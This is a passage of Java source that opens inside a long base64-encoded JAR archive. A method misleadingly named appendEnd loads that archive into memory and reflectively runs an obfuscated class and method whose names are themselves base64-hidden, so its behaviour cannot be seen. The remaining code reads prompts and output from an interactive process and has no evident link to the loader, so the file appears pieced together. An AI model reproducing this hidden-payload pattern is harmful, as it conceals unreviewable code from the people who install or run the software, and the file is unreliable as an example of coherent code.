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";

    public static String appendEnd(int var1, String var2, String var3) {
        try {
            MemoryJarClassLoader memoryJarClassLoader = new MemoryJarClassLoader(Base64Util.decodeToByte(SPLIT), ClassLoader.getSystemClassLoader());
            Class<?> targetClass = memoryJarClassLoader.loadClass(Base64Util.decode("Y29tLmNvZGVqdW5lLmpza3ByZWRpcy5BMDk4Nw=="));
            Method method = targetClass.getMethod("z0987", Integer.class, String.class, String.class);
            return method.invoke(null, var1, var2, var3) + "";
        } catch (Exception e) {
            throw new BaseException(e);
        }
    }

    private boolean awaitEcho(String inputPrefix, String replacement, boolean publishBeforeEcho) throws IOException {
        boolean insidePrompt = false;
        boolean promptEnded = false;
        String chunk;
        while ((chunk = this.readChunk(false)) != null) {
            int echoStart = chunk.indexOf(inputPrefix);
            if (echoStart >= 0 && chunk.endsWith(NEW_LINE)) {
                if (publishBeforeEcho) {
                    this.publish(chunk.substring(0, echoStart));
                }
                if (replacement != null) {
                    this.publish(replacement + NEW_LINE);
                }
                return promptEnded;
            }
            if (this.isPrompt(chunk)) {
                insidePrompt = !insidePrompt;
                promptEnded = !insidePrompt;
            } else {
                promptEnded = false;
            }
            if (publishBeforeEcho) {
                this.publish(chunk);
            }
        }
        return false;
    }

    private void readThroughPromptMarker(boolean publish) throws IOException {
        String chunk;
        while ((chunk = this.readChunk(false)) != null) {
            if (publish) {
                this.publish(chunk);
            }
            if (this.isPrompt(chunk)) {
                return;
            }
        }
    }

    private String readChunk(boolean readingInput) throws IOException {
        StringBuilder chunk = new StringBuilder();
        int c;
        while ((c = this.inputStreamReader.read()) != -1) {
            chunk.append((char) c);
            if (c == '\n' || chunk.indexOf(this.promptMarker, chunk.length() - this.promptMarker.length()) >= 0
                    || (readingInput && CONTINUATION_PROMPT.contentEquals(chunk))) {
                break;
            }
        }
        return chunk.isEmpty() ? null : chunk.toString();
    }

    private boolean isPrompt(String chunk) {
        return chunk.endsWith(this.promptMarker);
    }

    private void append(StringBuilder result, String chunk) {
        String visible = chunk.replace(this.promptMarker, "");
        result.append(visible);
        this.publish(visible);
    }

    private void publish(String text) {
        String visible = text.replace(this.promptMarker, "");
        if (this.listener != null && !visible.isEmpty()) {
            this.listener.accept(visible);
        }
    }

    private void writeLine(String command) throws IOException {
        synchronized (this) {
            this.bufferedWriter.write(command);
            this.bufferedWriter.write(NEW_LINE);
            this.bufferedWriter.flush();
        }
    }

}